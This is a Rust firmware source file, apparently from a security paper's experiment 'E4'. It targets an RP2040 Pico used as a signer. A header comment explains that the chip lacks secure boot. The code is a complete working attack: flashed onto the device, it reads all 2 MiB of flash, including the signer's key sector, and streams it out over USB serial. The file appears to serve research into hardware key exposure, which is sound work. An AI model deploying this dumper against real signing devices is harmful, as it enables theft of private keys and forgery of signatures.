//! E4, physical-access attack: attacker firmware for the signer Pico.
//!
//! The RP2040 has no secure boot. Anyone holding the Pico can hold BOOTSEL, flash their own firmware,
//! and that firmware can read the entire flash through the XIP memory map, including the signer's key
//! sector (0x101FF000). The RP2040 bootrom's RPI-RP2 drive does not provide a copy of flash
//! (only INDEX.HTM and INFO_UF2.TXT), so firmware like this is the attacker's route without a debug probe.
//!
//! This firmware image does not cover the last flash sector (see `memory.x`), so the key stays
//! in place: to be read here, and for the signer firmware once it is re-flashed.
//!
//! USB serial `c0de:cafd`. One-byte commands:
//! - `d`: send the entire flash (2 MiB raw, starting at 0x10000000), then an empty packet.
//! - `u`: reboot into BOOTSEL (to re-flash the signer firmware).

#![no_std]
#![no_main]

use core::panic::PanicInfo;

use embassy_executor::Spawner;
use embassy_futures::join::join;
use embassy_rp::bind_interrupts;
use embassy_rp::peripherals::USB;
use embassy_rp::usb::{Driver, InterruptHandler};
use embassy_usb::Builder;
use embassy_usb::class::cdc_acm::{CdcAcmClass, State};
use embassy_usb::driver::EndpointError;
use static_cell::StaticCell;

bind_interrupts!(struct Irqs {
    USBCTRL_IRQ => InterruptHandler<USB>;
});

type Serial = CdcAcmClass<'static, Driver<'static, USB>>;

const XIP_BASE: usize = 0x1000_0000;
const FLASH_SIZE: usize = 2 * 1024 * 1024;

#[panic_handler]
fn panic(_: &PanicInfo) -> ! {
    loop {
        cortex_m::asm::wfi();
    }
}

/// All of flash in 64-byte packets; the total is a multiple of 64, so it ends with an empty packet.
async fn dump(serial: &mut Serial) -> Result<(), EndpointError> {
    let mut packet = [0u8; 64];
    for offset in (0..FLASH_SIZE).step_by(packet.len()) {
        // SAFETY: XIP_BASE..XIP_BASE + FLASH_SIZE is memory-mapped flash and is always readable.
        unsafe {
            core::ptr::copy_nonoverlapping(
                (XIP_BASE + offset) as *const u8,
                packet.as_mut_ptr(),
                packet.len(),
            )
        };
        serial.write_packet(&packet).await?;
    }
    serial.write_packet(&[]).await
}

#[embassy_executor::main]
async fn main(_spawner: Spawner) {
    let p = embassy_rp::init(Default::default());
    let driver = Driver::new(p.USB, Irqs);
    let mut config = embassy_usb::Config::new(0xc0de, 0xcafd);
    config.manufacturer = Some("IF4020 Paper");
    config.product = Some("e4-dumper");
    config.serial_number = Some("dumper");

    static CONFIG_DESC: StaticCell<[u8; 256]> = StaticCell::new();
    static BOS_DESC: StaticCell<[u8; 256]> = StaticCell::new();
    static CONTROL_BUF: StaticCell<[u8; 64]> = StaticCell::new();
    static STATE: StaticCell<State> = StaticCell::new();

    let mut builder = Builder::new(
        driver,
        config,
        CONFIG_DESC.init([0; 256]),
        BOS_DESC.init([0; 256]),
        &mut [],
        CONTROL_BUF.init([0; 64]),
    );
    let mut serial = CdcAcmClass::new(&mut builder, STATE.init(State::new()), 64);
    let mut device = builder.build();

    let app = async {
        let mut cmd = [0u8; 64];
        loop {
            serial.wait_connection().await;
            while let Ok(n) = serial.read_packet(&mut cmd).await {
                match cmd[..n].first() {
                    Some(b'd') => {
                        if dump(&mut serial).await.is_err() {
                            break;
                        }
                    }
                    Some(b'u') => embassy_rp::rom_data::reset_to_usb_boot(0, 0),
                    _ => {}
                }
            }
        }
    };
    join(device.run(), app).await;
}
